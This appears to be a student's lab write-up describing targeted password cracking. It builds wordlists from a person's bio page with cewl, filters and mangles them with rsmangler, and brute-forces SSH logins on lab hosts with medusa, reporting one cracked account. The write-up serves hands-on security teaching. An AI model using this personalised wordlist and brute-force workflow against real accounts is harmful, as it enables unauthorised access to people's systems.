
## Generate list with cewl

```
cewl -w joe-passwords-long.txt -d 1 -v http://10.0.5.21/bios/joe
```
Then grep for just words with capital letters and create a shorter file
```
cat joe-passwords-long.txt | grep -o '\<[A-Z][a-z]*\>' > joe-new-passwords.txt
```

The file still has too many passwords in it so then I manually removed words that I didn't think were going to be in the password.
![joe-new-passwords](https://user-images.githubusercontent.com/61421800/135647506-f5762feb-fb6d-41f6-9e76-2bc78924e407.PNG)

This was the final word list that I used 

![joe-new-passwords-cut](https://user-images.githubusercontent.com/61421800/135653648-2c6abe5b-2bbb-426c-b998-860abd0ca104.PNG)


Then mangle the passwords up with rsmangler
```
rsmangler --file joe-new-passwords.txt -x 12 -m 9 --perms --double --reverse --swap > joe-mangled-passwords.txt
```
Then I ran medusa to try crack the password with the command 
```
medusa 
```

![joe-password-correct](https://user-images.githubusercontent.com/61421800/135651892-776f5ceb-83f5-448c-8bcc-05994d31001a.PNG)

Medusa found the password for jeastman, and I was able to successfully log into 10.0.5.20 with jeastman.

Then I tried cracking  joe eastman's ssh with the following commands
```
sudo medusa -h 10.0.5.20 -u joe.eastman -P joe-mangled-passwords.txt -M ssh 
```

Next moved onto Duane Dunston
First created a word list with cewl
![duane-cewl](https://user-images.githubusercontent.com/61421800/135653329-27ea7c0c-751a-452c-94a8-aaf490662d7c.PNG)

Again I grepped for just proper nouns and then created a new file. 

![duane-grep](https://user-images.githubusercontent.com/61421800/135654129-dc664ef7-a66a-4ea0-8f65-adca5128f7d4.PNG)

Although there are still too many words so I manually cut out words. Below is final word list used 

![duane-new-list-small](https://user-images.githubusercontent.com/61421800/135655400-566c5eb6-c8fa-4539-a230-827c58226158.PNG)

Then I inputted my small word list into rsmangler
```
rsmangler --file duane-new-passwords.txt -x 12 -m 9 --perms --double --reverse --swap > duane-mangled-passwords.txt
```
![duane-mangle](https://user-images.githubusercontent.com/61421800/135655981-4f29d728-24ab-4c0d-af5c-96366681bd3b.PNG)

## Reflection

Again it was very annoying when everyone was trying to brute force the ssh as there could only be so many ssh connections to the machine at once, and I had to wait until after lab 

